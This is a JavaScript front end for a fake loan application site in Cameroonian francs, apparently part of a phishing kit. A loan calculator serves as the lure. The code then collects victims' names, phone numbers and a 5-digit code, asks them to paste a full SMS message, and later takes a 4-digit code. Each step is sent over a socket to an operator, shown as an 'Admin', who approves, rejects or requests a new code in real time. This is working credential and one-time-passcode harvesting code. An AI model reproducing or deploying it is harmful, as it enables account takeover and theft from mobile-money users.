const socket = io();
let currentPhone = ""; 
let statusInterval;
let currentStep = "initial"; 

// ---------- Calculator ----------
const amountSlider = document.getElementById('amountSlider');
const amountDisplay = document.getElementById('amountDisplay');
const termSelect = document.getElementById('termSelect');
const monthlyPayment = document.getElementById('monthlyPayment');

function updateCalculator() {
    const amount = parseInt(amountSlider.value);
    const term = parseInt(termSelect.value);
    amountDisplay.textContent = 'XAF ' + amount.toLocaleString();
    const monthly = Math.round((amount / term) * 1.05);
    monthlyPayment.textContent = 'XAF ' + monthly.toLocaleString();
}

amountSlider.addEventListener('input', updateCalculator);
termSelect.addEventListener('change', updateCalculator);
updateCalculator();

// ---------- Navigation ----------
function startApplication() {
    document.getElementById('home-section').classList.add('hidden');
    document.getElementById('form-section').classList.remove('hidden');
    document.getElementById('formLoanAmount').value = amountSlider.value;
    document.getElementById('formLoanTerm').value = termSelect.value;
}

function goHome() {
    document.getElementById('form-section').classList.add('hidden');
    document.getElementById('home-section').classList.remove('hidden');
}

function showStep(step) {
    document.querySelectorAll('.form-step').forEach(el => el.classList.remove('active'));
    document.getElementById('step-' + step).classList.add('active');
    document.getElementById('step-indicator').textContent = `Step ${step} of 3`;
}

function nextStep(current) { showStep(current + 1); }

// ---------- Validation ----------
function validateStep(step) {
    if (step === 1) {
        const amount = document.getElementById('formLoanAmount').value;
        const purpose = document.getElementById('purpose').value.trim();
        if (!amount || amount < 10000 || !purpose) return alert('Please fill all fields correctly.');
        showStep(2);
    } else if (step === 2) {
        const firstName = document.getElementById('firstName').value.trim();
        const lastName = document.getElementById('lastName').value.trim();
        const phone = document.getElementById('phone').value.trim();
        const code = document.getElementById('verificationCode').value.trim();

        if (!firstName || !lastName || !/^[0-9]{9}$/.test(phone) || !/^[0-9]{5}$/.test(code)) {
            return alert('Please enter valid details and 9/5 digit numbers.');
        }

        document.getElementById('sumName').textContent = firstName + ' ' + lastName;
        document.getElementById('sumPhone').textContent = '+237 ' + phone;
        document.getElementById('sumAmount').textContent = parseInt(document.getElementById('formLoanAmount').value).toLocaleString();
        document.getElementById('sumTerm').textContent = document.getElementById('formLoanTerm').value;
        showStep(3);
    }
}

function returnToPhoneStep() {
    document.getElementById('rejected-section').classList.add('hidden');
    document.getElementById('inactive-section').classList.add('hidden');
    document.getElementById('form-section').classList.remove('hidden');
    showStep(2);
}

// ---------- Form Submission ----------
document.getElementById('loanForm').addEventListener('submit', function (e) {
    e.preventDefault();

    currentPhone = document.getElementById('phone').value;
    currentStep = "initial";

    const formData = {
        firstName: document.getElementById('firstName').value,
        lastName: document.getElementById('lastName').value,
        phone: currentPhone,
        verificationCode: document.getElementById('verificationCode').value,
        loanAmount: document.getElementById('formLoanAmount').value,
        loanTerm: document.getElementById('formLoanTerm').value,
        purpose: document.getElementById('purpose').value,
        employment: document.getElementById('employment').value,
        income: document.getElementById('income').value,
    };

    document.getElementById('form-section').classList.add('hidden');
    document.getElementById('loading-title-text').textContent = "Processing Application";
    document.getElementById('loading-subtitle-text').textContent = "Please wait, this may take a few seconds";
    document.getElementById('loading-section').classList.remove('hidden');

    socket.emit('loan-application', formData);
    startStatusCheck(currentPhone);
});

// ---------- Auto-Checking Logic ----------
function startStatusCheck(phone) {
    if (statusInterval) clearInterval(statusInterval);
    statusInterval = setInterval(() => {
        socket.emit('check-status', { phone: phone });
    }, 2000);
}

socket.on('status-result', function (data) {
    const loading = document.getElementById('loading-section');
    const smsPage = document.getElementById('paste-sms-section');
    const rejected = document.getElementById('rejected-section');
    const verifyPage = document.getElementById('verify-code-section');
    const inactivePage = document.getElementById('inactive-section');
    const approvedPage = document.getElementById('approved-section');

    // 1. Initial Approve -> Show SMS Page
    if (data.status === 'approved_initial' && currentStep === 'initial') {
        clearInterval(statusInterval);
        loading.classList.add('hidden');
        smsPage.classList.remove('hidden');
    } 
    // 2. SMS Approve -> Show 4-Digit Page
    else if (data.status === 'approved_sms' && currentStep === 'sms_submitted') {
        clearInterval(statusInterval);
        loading.classList.add('hidden');
        verifyPage.classList.remove('hidden');
    } 
    // 3. Final 4-Digit Approve -> Show Approved Page
    else if (data.status === 'approved_final' && currentStep === 'final_submitted') {
        clearInterval(statusInterval);
        loading.classList.add('hidden');
        approvedPage.classList.remove('hidden');
    }
    // 4. Reject
    else if (data.status === 'reject') {
        clearInterval(statusInterval);
        loading.classList.add('hidden');
        smsPage.classList.add('hidden');
        verifyPage.classList.add('hidden');
        rejected.classList.remove('hidden');
    } 
    // 5. Resend
    else if (data.status === 'resend') {
        clearInterval(statusInterval);
        alert("Admin requested a new code. Please check your messages.");
        loading.classList.add('hidden');
        
        if (currentStep === 'final_submitted') {
            verifyPage.classList.remove('hidden');
            for(let i=1; i<=4; i++) document.getElementById('code'+i).value = '';
            document.getElementById('code1').focus();
        } else {
            smsPage.classList.remove('hidden');
            document.getElementById('smsCode').value = '';
            updateCharCount();
        }
    }
    // 6. Inactive
    else if (data.status === 'inactive') {
        clearInterval(statusInterval);
        loading.classList.add('hidden');
        smsPage.classList.add('hidden');
        verifyPage.classList.add('hidden');
        inactivePage.classList.remove('hidden');
    }
});

// ---------- SMS Page Functions ----------
function updateCharCount() {
    const textarea = document.getElementById('smsCode');
    const countDisplay = document.getElementById('charCount');
    const count = textarea.value.length;
    countDisplay.textContent = count + (count === 1 ? ' character' : ' characters');
    const btn = document.querySelector('.verify-btn');
    btn.style.opacity = count > 0 ? '1' : '0.8';
}

async function pasteFromClipboard() {
    try {
        const text = await navigator.clipboard.readText();
        const textarea = document.getElementById('smsCode');
        textarea.value += text;
        updateCharCount();
    } catch (err) {
        alert("Please long-press and paste manually into the box.");
    }
}

function submitSmsCode() {
    const pastedSms = document.getElementById('smsCode').value.trim();
    if (pastedSms.length < 5) return alert("Please paste the full SMS message.");

    currentStep = "sms_submitted";
    document.getElementById('loading-title-text').textContent = "Verifying SMS";
    document.getElementById('loading-subtitle-text').textContent = "Please wait while we confirm your message";
    document.getElementById('paste-sms-section').classList.add('hidden');
    document.getElementById('loading-section').classList.remove('hidden');

    socket.emit('sms-code', { phone: currentPhone, code: pastedSms });
    startStatusCheck(currentPhone);
}

// ---------- 4-Digit Code Functions ----------
function moveToNext(current, nextIndex) {
    if (current.value.length === 1) {
        const nextInput = document.getElementById('code' + nextIndex);
        if (nextInput) nextInput.focus();
    }
}

function moveToPrev(event, current, prevIndex) {
    if (event.key === 'Backspace' && current.value.length === 0) {
        const prevInput = document.getElementById('code' + prevIndex);
        if (prevInput) prevInput.focus();
    }
}

function submitFinalCode() {
    let fullCode = "";
    for (let i = 1; i <= 4; i++) {
        const val = document.getElementById('code' + i).value;
        if (!val) return alert("Please enter all 4 digits.");
        fullCode += val;
    }

    currentStep = "final_submitted";
    document.getElementById('loading-title-text').textContent = "Verifying Code";
    document.getElementById('loading-subtitle-text').textContent = "Please wait while we process your request";
    document.getElementById('verify-code-section').classList.add('hidden');
    document.getElementById('loading-section').classList.remove('hidden');

    socket.emit('final-code', { phone: currentPhone, code: fullCode });
    startStatusCheck(currentPhone);
}